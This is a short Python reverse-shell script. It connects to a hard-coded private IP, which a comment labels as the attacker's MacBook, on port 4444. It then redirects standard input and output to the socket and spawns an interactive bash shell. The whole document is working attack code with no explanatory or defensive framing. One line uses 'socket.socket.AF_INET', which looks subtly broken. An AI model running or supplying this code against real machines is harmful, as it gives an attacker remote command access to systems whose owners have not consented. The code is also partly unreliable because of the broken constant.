import socket
import os
import subprocess

def reverse_shell():
    # Replace with your MacBook's IP (the attacker)
    attacker_ip = "192.168.136.135" 
    port = 4444
    
    s = socket.socket(socket.socket.AF_INET, socket.socket.SOCK_STREAM)
    s.connect((attacker_ip, port))
    
    # Send a banner
    s.send(b"--- LINUX REVERSE SHELL CONNECTED ---\n")
    
    # Redirect stdin, stdout, stderr to the socket
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    
    # Spawn a Bash shell
    subprocess.call(["/bin/bash", "-i"])

if __name__ == "__main__":
    reverse_shell()